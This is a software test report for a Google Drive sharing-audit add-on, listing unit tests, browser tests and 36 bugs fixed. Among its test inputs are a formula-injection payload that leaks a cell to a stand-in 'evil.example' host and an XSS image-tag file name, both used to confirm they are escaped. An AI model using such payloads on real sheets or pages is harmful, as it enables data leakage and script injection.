# Guardian for Drive test report

Version 1.1.0, tested 2026-12-08. Built on the owner's latest version of Guardian for Drive (`/home/user/gsheet/Guardian_for_Drive`). There was no earlier reviewed version of this add-on, so this report is a full review of the owner's version, compared with the January original (`audit/batch2-FormFlow-to-LoanWise.md` and the original code).

## Decision for the owner: the restricted `drive` scope

Guardian keeps `https://www.googleapis.com/auth/drive`, a **restricted** scope. Publishing an add-on that requests it publicly needs Google's OAuth verification plus a yearly third-party security assessment (CASA); an add-on published only inside one Google Workspace organisation does not.

Why it is needed: the whole product is reading the sharing of files the user already has (`getSharingAccess`, `getEditors`, `getViewers` on every file in a folder) and changing it (`setSharing`, `removeEditor`, `removeViewer`, `addViewer`). Alternatives considered:

| Alternative | Why it does not work |
|---|---|
| `drive.file` | Only covers files the add-on created or the user opened with it. Guardian would see none of the user's existing files, so it could audit nothing. |
| `drive.file` + Google Picker | The user would pick each file or folder to grant access; whether picking a folder grants access to everything inside it is not something DriveApp documents, it needs a Cloud project, an API key and a new UI, and it still could not run scheduled audits of a whole folder tree. A large separate project. |
| `drive.readonly` or `drive.metadata.readonly` | Both are restricted too, and neither allows fixes. They would only make sense for a read-only edition (audit without Fix Permissions). |
| Admin SDK / Drive audit reports | Workspace administrators only, and a different product. |

Options: (1) keep `drive` and go through verification and the assessment; (2) publish privately to your own Workspace domain, where the restricted scope needs no verification; (3) ship a read-only edition with `drive.metadata.readonly` (still restricted, so it only helps if the assessment of a read-only app is easier for you). The code and the listing (`marketplace.json`, README) say plainly that Guardian can see, edit and change the sharing of all your Drive files.

Mail no longer needs a restricted scope: summaries are sent with `MailApp` (`script.send_mail`) instead of `GmailApp` (`https://mail.google.com/`).

## How it was tested

| Layer | Command | What it covers | Result |
|---|---|---|---|
| Static checks | `npm run check` (also part of `npm test`) | Syntax, sidebar and dialog to server wiring, menu handlers, Apps Script API usage typechecked against `@types/google-apps-script`, manifest scopes, inline handlers, unescaped `innerHTML` | 0 errors, 0 warnings (the owner's version: 1 error, 2 warnings, see bug 1) |
| Runtime smoke tests | `npm test` | The add-on loads, `onOpen` builds the menu in `AuthMode.NONE` and `FULL` with `createAddonMenu()`, every menu item runs on a sample spreadsheet, alone and one after another | pass |
| Unit tests | `npm test` (`test/guardian_for_drive.test.mjs`) | 25 tests, listed below | 25/25 pass |
| Browser test (generic) | `npm run test:ui` (`test-ui/ui.test.mjs`) | Renders the sidebar, Settings and Scheduler in headless Chromium with `google.script.run` wired to the real server code, fills fields and clicks every visible button | pass |
| Browser test (flows) | `npm run test:ui` (`test-ui/guardian_for_drive-flows.test.mjs`) | Two scripted sessions, described below | pass |

Totals: `npm test` 40 tests (static, smoke and unit), 40 pass, 0 fail; `npm run test:ui` 6 tests, 6 pass, 0 fail.

### Unit tests (`test/guardian_for_drive.test.mjs`)

The mock's Drive files ignore `removeEditor`/`removeViewer` and always name the current user as owner, so the tests wrap each test file with the documented Drive behaviour (see "Mock gaps").

1. A sidebar scan (`runSecurityScan` through `google.script.run`) returns plain data with no `Date`; the counts are right (a public file, a public folder and a public image in it, all high risk and counted as public, 1 file shared outside the domain, 1 private file not listed); the report sheet has the title in A1, the scan time in the spreadsheet's time zone (Tokyo), "Complete", the header in row 6 and the four risky rows with their location, reasons and a readable type (Google Docs, Word, Folder, Image); the scan is in the history with the time formatted in Tokyo.
2. A file named `=HYPERLINK("https://evil.example/?leak="&A1,"Open")` and an owner address starting with `+` are written as text: the sheet holds no formula.
3. A folder deeper than the depth limit is not silently skipped: the scan is marked incomplete with the reason, the folder is listed as a `NOT SCANNED` row with its path and link, and the caveat says the scan did not cover everything.
4. The file limit stops a scan at exactly 100 files; the folder it stopped in is listed as "Only partly scanned" and its subfolder as "Not reached".
5. A file whose sharing cannot be read is reported as `NOT CHECKED` and counted, never as safe.
6. With "Include files owned by other people" off, a public file owned by someone else is left out and the caveat says so; the detailed report lists files with no risk as `NONE`.
7. With a personal `gmail.com` account the external-sharing check is switched off with a notice; after setting an organisation domain in Settings the same file counts as shared outside and medium risk.
8. A pasted folder link (with `?usp=sharing`) scans that folder only; text that is not a link, a folder that cannot be opened and an unoffered scan size each get a clear error.
9. Quick Drive Scan next to a user sheet called "Quick Scan Results" leaves that sheet exactly as it was, writes "Quick Scan Results (2)" and reuses it on the next run (extra rule 1: a sheet is only cleared when its A1 holds Guardian's report title).
10. The history export next to a user sheet called "Drive Scan History" leaves it alone and writes and then reuses "Drive Scan History (2)", with the folder, "Complete" and the 20-scan note.
11. Fix Permissions on Guardian's own report: only the selected row is changed, after a YES/NO confirmation that names the item, says link sharing will be turned off and that people added by name keep access; the Fix Status column records the change with a time in the spreadsheet's zone.
12. Refusal paths: Cancel at the fix prompt, an unknown fix name and No at the confirmation each change nothing in Drive and nothing in the sheet.
13. Refusal paths: a sheet that is not a report, a selection with only the header, and more than 25 rows are refused before any fix is offered; a hidden row inside the selection is skipped and the prompt says so.
14. Change editors to viewers: each other editor becomes a viewer (`removeEditor` then `addViewer`), the owner and the current user keep edit access, existing viewers stay.
15. Remove external collaborators: only the outside editor and viewer listed in the confirmation are removed (`removeViewer` is never called on an editor); someone who shares the file while the confirmation is open keeps access.
16. Link sharing that changed while the confirmation was open (to domain sharing) is left alone and the Fix Status says why.
17. Remove external is refused without an organisation domain; an item whose link sharing was already turned off asks no confirmation and changes nothing.
18. Schedules (extra rule 2): a trigger of the same handler belonging to another spreadsheet, and that spreadsheet's stored schedule, survive creating, replacing and removing this spreadsheet's schedule; the trigger's unique ID is kept in the user's properties under a key with the spreadsheet ID; midnight stays midnight; the trigger uses the spreadsheet's time zone; nothing is kept in document properties; invalid frequency and day 31 are refused.
19. A trigger of this user that no schedule points to (left by version 1.0) is never deleted by name: saving a schedule explains the problem, removing says there is nothing to remove; when that trigger fires it removes itself, and a schedule can then be saved.
20. A scheduled run audits the saved folder, writes "Scheduled Audit <date>", records the last run and emails the user a summary with `MailApp`; with summaries turned off no email is sent; a trigger that no schedule owns removes only itself.
21. A schedule saved by version 1.0 (document properties) is taken over by the user whose trigger it is, with its creation time shown in the spreadsheet's zone.
22. Settings belong to the user: reading them writes nothing; saving normalises the domain (`@Acme.Example` to `acme.example`) and ignores unknown keys; an unoffered scan size, a personal email provider and text that is not a domain are refused.
23. Audit Report (a dead-end alert before) audits My Drive with the saved settings and writes the "Drive Security Audit" sheet.
24. The folder list offers My Drive first, then its top-level folders sorted by name (no nested folders).
25. When the user's own email cannot be read, Change editors to viewers is refused before any confirmation: nothing changes in Drive and the message names the item and the reason.

### Browser flow tests (`test-ui/guardian_for_drive-flows.test.mjs`)

1. In a 300 px sidebar: the scan options saved in Settings are preselected; the folder list shows a folder named `<img src=x onerror=...>` as text (no script runs); the Clients folder is selected and scanned: the stat cards show 1 high and 1 medium risk, the summary names the report sheet, a complete scan shows no warning, the report (detailed, from the saved setting) lists the folder and its three files, and Recent Scans shows the scan. A Quick Scan of a My Drive with 120 more files stops at 100 and the sidebar shows a persistent "did NOT cover everything" warning with the folders not scanned. A pasted text that is not a folder link gives an error that stays on screen, and no sheet is written. The sidebar is 700 px high here: after each scan the results are scrolled into view below the sticky header (also when the scan is started from the Quick Scan button at the top), and so is the error. No page errors, console errors or unsendable values.
2. Settings: `gmail.com` as organisation domain is refused with the reason; `@Acme.Example`, 100 files and summaries off are saved to the user's properties and the field shows `acme.example`. Scheduler: the time zone note shows the spreadsheet's zone, "Email summaries are off" reflects the setting, a daily 06:00 audit of Clients is saved (one trigger, hour 6, `Asia/Tokyo`), the current schedule reads "every day around 06:00 (Asia/Tokyo), auditing Clients" with "Last run: not yet", and Remove deletes the trigger.

## What the owner's version had already fixed

Compared with the January original: the Scheduler and Settings dialogs exist (they were menu items pointing at missing files); `resolveUserDomain` switches the external-sharing check off with a notice instead of flagging every collaborator when the account email is blank or a personal address, and an organisation domain can be set (`Code.gs:104-155`); the scan is breadth-first with a file cap, a folder depth cap and a time budget instead of unbounded recursion, and the `Utilities.sleep` calls are gone (`Code.gs:207-340`); fixes are previewed and need a YES/NO confirmation listing what will be revoked (`Code.gs:605-816`); the schedule can be read back and removed (`getScheduleConfig`, `removeScheduledAudit`); `onInstall` builds the menu; the scan history can be written to a sheet (`exportScanHistory`, which DEEP_AUDIT.md lists as a cleared stub); the sidebar escapes everything it inserts. All of this is kept, rewritten where the bugs below required it.

## Bugs found in the owner's version

Line numbers refer to the owner's files in `/home/user/gsheet/Guardian_for_Drive/`.

| # | Where | Symptom | Fix |
|---|---|---|---|
| 1 | `Code.gs:1222`, `appsscript.json` | Scheduled summaries are sent with `GmailApp`, which needs `https://mail.google.com/` (restricted); the manifest requests `gmail.send`, which `GmailApp` does not accept, so the email failed with an authorization error (our checker: `MANIFEST_SCOPE_MISSING`, `MANIFEST_SCOPE_EXTRA`, `SCOPE_RESTRICTED`). | `MailApp.sendEmail` with `script.send_mail`, after checking the remaining quota. |
| 2 | `Code.gs:250-251`, `294-295`; `Sidebar.html:826-842` | The scan result contains `Date` objects (`created`, `lastUpdated`) for every risky file. `google.script.run` delivers `null` for such a result, so as soon as one risky file was found the sidebar threw on `result.success`: no report, no counts. | The sidebar calls `runSecurityScan`, which writes the report on the server and returns a plain summary (dates as ISO strings). |
| 3 | `Code.gs:443-455`, `87`; `Sidebar.html:836-842`, `890` | Writing a report deletes any sheet with the same name ("Quick Scan Results", "Drive Security Audit", "Security Scan <date>"), including a sheet the user made; the sidebar sent the whole file list back to the public `createAuditSheet`, which accepted any sheet name. | Reports are written by the server only. A sheet is reused only when its A1 holds Guardian's title; otherwise "<name> (2)", "(3)"... is used. Test 9. |
| 4 | `Code.gs:1430-1436` | The history export clears any sheet called "Drive Scan History". | Same marker rule (recognises version 1.0's history sheet by its headers). Test 10. |
| 5 | `Code.gs:477-495` | Drive names, owners and reasons are written unescaped: a file shared with you called `=IMPORTXML(...)` becomes a live formula in your report. | Text starting with `=`, `+`, `-` or `@` is written with a leading apostrophe. Test 2. |
| 6 | `Code.gs:1276-1292` | Fix Permissions reads the headers from row 1, but the report's header is in row 6 (five summary rows are inserted above it), so the menu item always answered "This is not a Guardian audit sheet" on Guardian's own reports: no fix was reachable. | The header row is found in the top 10 rows; rows above it are never treated as data. Test 11. |
| 7 | `Code.gs:1292-1310`, `818-883` | The selection is used as one block: rows hidden by a filter inside it were fixed too (filter to HIGH, select the visible rows, and the hidden ones changed as well); there was no limit on how many files one confirmation covered. | Hidden rows are skipped and counted; at most 25 items per confirmation, and a confirmation too long to read is refused. Test 13. |
| 8 | `Code.gs:744-779`, `851` | The fix re-reads the file and acts on whoever is there at that moment, not on the list the user approved: someone shared during the confirmation was removed too. | The approved plan is applied: only the people and the access listed are removed, and only if still present. Tests 15, 16. |
| 9 | `Code.gs:752-757` | Change editors to viewers also downgrades the current user (who then cannot share the item any more, so `addViewer` can fail and leave them with no access). | The owner and the current user keep edit access; a failed `addViewer` is reported. Test 14. |
| 10 | `Code.gs:770-777` | Remove external calls both `removeEditor` and `removeViewer` on every outside address, and would remove the current user if their own address is outside the domain. | Editors are removed with `removeEditor`, viewers with `removeViewer`; the current user is kept. Test 15. |
| 11 | `Code.gs:619-625`, `748` | The preview warns that turning off link sharing "also removes every individually shared collaborator" (it does not: `setSharing(PRIVATE, NONE)` only changes link sharing), and an item that is already private is shown as a change and changed again. | Accurate preview ("people added by name keep their access"); nothing to change means no confirmation. Tests 11, 17. |
| 12 | `Code.gs:734`, `851`; `fixFilePermissions`, `bulkFixPermissions` | Both are public server functions: `fixFilePermissions(id, action, { confirmed: true, skipDialog: true })` from `google.script.run` changed sharing without any dialog. | Fixes are private functions reached only through Fix Permissions and its confirmation. |
| 13 | `Code.gs:240-256` | A risky folder is added to the risky total but never to the Public or External counts, so a folder shared with anyone with the link did not show in the Public figure of the sidebar, the report summary or the email. | Folders are counted like files; the report's Type column says Folder, and folder fixes say they also affect the contents. Test 1. |
| 14 | `Code.gs:319-321`, `316`, `229-235` | Folders below the depth cap are dropped without a word; when the file cap is hit the folder being scanned and its subfolders are not in the list of folders still to scan; a folder that cannot be opened is skipped silently, including the folder being scanned, which gives "success", 0 files, complete. | Every folder not fully scanned is listed (partly scanned, not reached, too deep, could not be opened) in the summary, the caveats and as `NOT SCANNED` rows with links; an unopenable target is an error. Tests 3, 4, 8. |
| 15 | `Code.gs:424-437` | A file whose sharing could not be read is returned as risk `NONE`, i.e. counted as safe. | `NOT CHECKED`, counted and listed. Test 5. |
| 16 | `Code.gs:286`, `240`; `Settings.html:215`; `Sidebar.html:615` | "Perform risk analysis" (sidebar and Settings) turned off listing entirely: with it off, a scheduled audit reported 0 issues whatever it found. "Include shared files" was ignored by the server. | Risk analysis always runs (the option is removed); "Include files owned by other people" really filters by owner. Test 6. |
| 17 | `Code.gs:80`, `231` | Scans of My Drive open the folder `'root'` with `getFolderById`; when that fails the scan reports success with 0 files (bug 14). | `DriveApp.getRootFolder()`. |
| 18 | `Code.gs:973-1000`, `1169` | Only scheduled audits are recorded in the history: Recent Scans and the history export never showed a sidebar or menu scan. No lock around the read-modify-write. | Every scan is recorded, under the document lock, with folder, completeness and report sheet. Test 1. |
| 19 | `Code.gs:888-949` | Settings are document properties shared by every editor (one editor turning off email summaries stopped another's), defaults are written on read, unknown keys and any domain are stored (`gmail.com` made every Gmail address internal). | User properties; validated; reading writes nothing. Test 22. |
| 20 | `Code.gs:1038-1095`, `1185-1196` | Saving or removing a schedule deletes every `runScheduledAudit` trigger of the user, in every spreadsheet (`getProjectTriggers` returns the user's add-on triggers everywhere): a schedule saved in one spreadsheet silently cancelled the user's schedules in all others. | The trigger's unique ID is stored per user and spreadsheet; only that trigger is replaced or deleted. Tests 18, 19. |
| 21 | `Code.gs:1076-1081`, `1103-1125`, `1146` | The schedule is one document property while triggers belong to users: a second editor saving a schedule overwrote the first editor's, whose trigger then ran the second editor's settings; "trigger active" was true if the user had such a trigger in any spreadsheet. | One schedule per user and spreadsheet in user properties; "active" checks that exact trigger; version 1.0 schedules are taken over by their trigger's owner. Test 21. |
| 22 | `Code.gs:1050`, `1059`, `1067` | `config.hour || 9`: a schedule at midnight ran at 9 AM. | Hours 0 to 23 validated and kept. Test 18. |
| 23 | `Code.gs:1047-1068`, `appsscript.json` | Triggers have no `inTimezone`, so the hour is in the script's time zone (`Africa/Lagos` in the manifest), not the spreadsheet's; the Scheduler shows no time zone. | `inTimezone(spreadsheet time zone)`; the dialog names the zone; manifest `Etc/UTC`. |
| 24 | `Code.gs:490-491`, `580`, `1166`, `1209`; `Sidebar.html:838-839`, `1016`; `Scheduler.html:323` | Dates with `toLocaleString`/`toLocaleDateString`: script time zone and server locale (sheet names like "Scheduled Audit 12/8/2026"). | `Utilities.formatDate` in the spreadsheet's time zone; real date cells in the report. Tests 1, 21. |
| 25 | `Code.gs:1144-1180`, `1203` | A failed scheduled audit is only logged; nobody is told. The summary goes to `getActiveUser()`, which can be blank in a trigger. | The last run (time, success, message) is shown in the Scheduler, a failure is emailed; the summary goes to the trigger's owner (`getEffectiveUser`). Test 20. |
| 26 | `Code.gs:1253-1259` | Audit Report only shows an alert pointing elsewhere. | Runs a real audit of My Drive with the saved settings. Test 23. |
| 27 | `Code.gs:1005-1033` | `getDriveFolders` returns `[]` on any error (the sidebar then said "No folders found, check your Drive permissions") and lists every top-level folder unbounded and unsorted. | Errors reach the sidebar; up to 200 folders sorted by name; any folder can be pasted as a link. Test 24. |
| 28 | `Sidebar.html:913-932`, `867` | The progress bar is fake (`Math.random()` steps up to 90 %, unrelated to the scan). | An honest "Scanning..." with real elapsed seconds. |
| 29 | `Sidebar.html:1059-1078`, `862`, `908`, `994-996`, `1051-1057` | Every message disappears after 5 seconds, including the warning that a scan was incomplete; scan failures show "Error during security scan" without the reason; history failures only reach the console; Settings and Schedule calls have no failure handler. | Warnings and errors stay (with a close button) and the caveats are a separate persistent list; every call shows the server's message. |
| 30 | `Sidebar.html:768` | Folder IDs are put unescaped into inline `onclick` attributes. | `data-` attributes, escaped, with one click listener. |
| 31 | `Sidebar.html:673`; `Code.gs:1232-1248`; README | The sidebar tip points at an "Actions" column that does nothing; About and README claim "One-click permission fixes", emailing file owners, the Drive Advanced Service and sharing policies, none of which exist. | Accurate tips, About and README. |
| 32 | `Code.gs:61`, `Sidebar.html:1` | `setWidth(400)` on a sidebar is ignored (sidebars are 300 px); the sidebar starts with a UTF-8 byte order mark. | Removed; layout checked at 300 px. |
| 33 | `Code.gs:12`, `900-903`, `1391-1404`, `293` | Unused `BATCH_SIZE`, settings keys never read (`autoSchedule`, `scheduleFrequency`, `excludedFolders`, `customRules`), unused `include` and `getVersion`, and a `getSize()` call per file that nothing used. | Removed. |
| 34 | `Sidebar.html:537`, `634`, `1059-1070` | In the 300 px sidebar the results are far below the Quick Scan button at the top, and messages appear at the top while Start Security Scan is at the bottom. Nothing is scrolled into view, so after a scan the user can see neither the counts nor an error without scrolling. | The progress, the results and any error are scrolled into view, clear of the sticky header. Flow test 1 (700 px high sidebar). |
| 35 | `Code.gs:290`, `480` | The report's Type column holds the raw MIME type (`application/vnd.google-apps.document`, `application/vnd.openxmlformats-officedocument.wordprocessingml.document`, `image/png`). | Readable names: Google Docs/Sheets/Slides/Forms, PDF, Word, Excel, PowerPoint, Image, Video, Folder and so on. Test 1. |
| 36 | `Code.gs` `previewPermissionFix_` (found in the final review) | If the add-on could not read the user's own email, the plan had no address to leave out, so Change editors to viewers or Remove external collaborators could list the user and take away their own access. | Both fixes are refused with "Nothing was changed" when the email is unknown; turning off link sharing still works. Test 25. |

## Features ported

None: there was no reviewed version of Guardian for Drive to port from, and the January original has nothing the owner's version lacks.

## Owner features changed or removed

- `createAuditSheet`, `fixFilePermissions`, `bulkFixPermissions`, `previewPermissionFix`, `previewBulkPermissionFix`, `saveScanToHistory`, `sendAuditNotification`: no longer callable from the browser (bugs 3, 12); their work is done by private functions.
- `deleteScheduledAuditTriggers`: removed (bug 20).
- "Perform risk analysis" (sidebar checkbox and setting `riskAnalysisEnabled`): removed (bug 16). "Generate detailed report" (which only renamed the sheet) now really lists every file checked (setting `includeNoRiskFiles`).
- The fake progress animation `simulateScanProgress`: removed (bug 28).
- The Fix Permissions prompt also accepts 1, 2 or 3 instead of typing the fix name; the names still work.

## Checkers

- `npm run check`: 0 errors, 0 warnings (owner's version: 1 error, 2 warnings, bug 1).
- The owner's checkers (`/home/user/gsheet/tools`, copied to a scratch folder and run on the final `src/` laid out as `Guardian_for_Drive/`): `addon`, `apisig`, `blast`, `callgraph`, `crud`, `dead`, `finance`, `formula`, `honesty`, `idtest`, `injection`, `locale`, `logic`, `preview`, `scopes`, `silent`, `smoke`, `stub`, `tz`, `undo`, `ux`, `wiring`, `xss` report no findings. Disagreements and gaps:
  - `run`: "getDriveFolders(): rootFolder.getFolders is not a function". Their mock's `getRootFolder()` has no `getFolders` (real folders do). The owner's version passed only because it returned `[]` on any error (bug 27).
  - `scopes` reports nothing on the owner's version, although `GmailApp` needs `https://mail.google.com/`, not `gmail.send` (bug 1).
  - `tz` reports nothing on the owner's version, although it formats dates with `toLocaleString` and `toLocaleDateString` (bug 24); `honesty` does not flag the `Math.random()` progress bar (bug 28); `injection` only feeds add/create functions, so it cannot see Drive names reaching the report (bug 5); `ux` does not flag `setWidth(400)` on the sidebar.
  - `crud` (createScheduledAudit refused without a frequency), `preview` (previewPermissionFix_ needs an item and a fix) and `formula` (three private helpers) could not exercise those functions; unit tests 11-20 cover them.

## Mock gaps worked around (not edited)

- `File.removeEditor` / `removeViewer` do nothing in the mock; real Drive removes the person (`removeEditor` also removes viewer access; `removeViewer` has no effect on an editor). `addViewer` adds an editor to the viewers; real Drive ignores it. The tests wrap the files with the real behaviour.
- `File.getOwner()` always returns the current user; real Drive returns the owner (or `null` in shared drives). Wrapped in the tests.
- `Sheet.isRowHiddenByFilter()` always returns `false`, so only rows hidden by the user are tested; filtered rows are a manual check.
- `getActiveRangeList()` only holds the active range; selections of several separate ranges are a manual check.
- Clock triggers have no source document, so the mock allows one clock trigger per runtime; a trigger of "another spreadsheet" is simulated with a `sourceId`.
- The mock keeps the active spreadsheet as a file in My Drive, so scans of My Drive count it.
- The site builder draws the screenshot's cells without text overflow, so the report's long summary line in A5 widens column A in `docs/assets/screenshot-1.png`; in Sheets that line runs across the empty cells to its right.

## Known limitations

- **Restricted `drive` scope** (see the decision above).
- Each file needs four or five Drive calls. Expect a few hundred files per minute; a 2000-file scan will usually stop at the 4.5-minute budget and say so. Scan large folders one at a time.
- `getEditors` and `getViewers` return nobody for items you can only view, so their individual sharing is invisible to Guardian (their link sharing is still checked).
- Items in shared drives have no owner; "Include files owned by other people" off keeps them. Shared drive managers may not be removable with DriveApp; the failure is reported per person.
- A My Drive scan walks the My Drive folder tree: files shared with you that are not in My Drive are not scanned.
- Scheduled audits rely on Apps Script running the trigger in the spreadsheet's context (`SpreadsheetApp.getActiveSpreadsheet()`, so the add-on can keep `spreadsheets.currentonly`). Google does not run installable triggers in test deployments; verify once with the copy-and-paste install or a published version. A trigger runs within about an hour of the chosen time.
- Fixes have no undo. Guardian shows exactly what will be revoked and records what it did in the Fix Status column; restore access in Google Drive if needed. Google may email a person whose access changed.
- The history keeps the last 20 scans of the spreadsheet.
- The specs folder describes a larger system than this add-on implements.

## Manual checklist (real Google Sheets)

1. Install the test deployment and open a spreadsheet: **Extensions > Guardian for Drive** shows Open Security Scanner, Quick Drive Scan, Audit Report, Fix Permissions, Schedule Audit, Settings and About. Authorization lists Drive (see, edit, create and delete your Drive files) and sending email as you; nothing about reading Gmail.
2. Make a test folder with a file shared "Anyone with the link", a file shared with an address outside your domain and a private file. Paste the folder's link in the sidebar and scan: the counts match, the report has the scan time in the spreadsheet's time zone (File > Settings), Recent Scans shows the scan.
3. Name a file in that folder `=1+1` and rescan: the report shows the text `=1+1`, not `2` (LIVE_TEST_FINDINGS.md, formula injection).
4. Create a sheet called "Quick Scan Results" with some text, then run Quick Drive Scan: your sheet is untouched and the report is "Quick Scan Results (2)".
5. In a folder with more than 100 files, run Quick Scan: the sidebar keeps a warning that the scan did not cover everything and the report ends with `NOT SCANNED` rows.
6. Select the public file's row, Fix Permissions, type 1: the confirmation names the file; answer No and check the Share dialog in Drive (still public). Repeat with Yes: link sharing is off, people added by name still have access, Fix Status is filled.
7. On a file where a colleague is editor, Fix Permissions, 2: the colleague becomes a viewer, you stay an editor. Note whether Google emailed the colleague.
8. Set your organisation domain in Settings, then Fix Permissions, 3 on the externally shared file: only the outside address is removed. With a personal gmail.com account and no domain the fix is refused.
9. Filter the report's Risk Level column to HIGH, select all visible rows and run Fix Permissions: the prompt says how many hidden rows were skipped, and only visible rows are changed. Select two separate ranges with Ctrl/Cmd: both are offered.
10. Schedule Audit: the dialog shows the spreadsheet's time zone; save a daily audit at the next hour. Within about an hour a "Scheduled Audit <date>" sheet appears, a summary email arrives from you to you, and the Scheduler shows the last run.
11. In a second spreadsheet save another schedule; remove the schedule in the first one: the second still runs (your triggers are listed at script.google.com, My Triggers).
12. As a second editor of the spreadsheet open Settings and Schedule Audit: you see your own settings and no schedule; saving yours does not change the first user's.
13. View the history (sidebar History): a "Drive Scan History" sheet lists the scans; a sheet of yours with that name is left alone.
14. Scan a folder in a shared drive: the owner shows as Unknown and fixes report any person Drive refuses to remove.
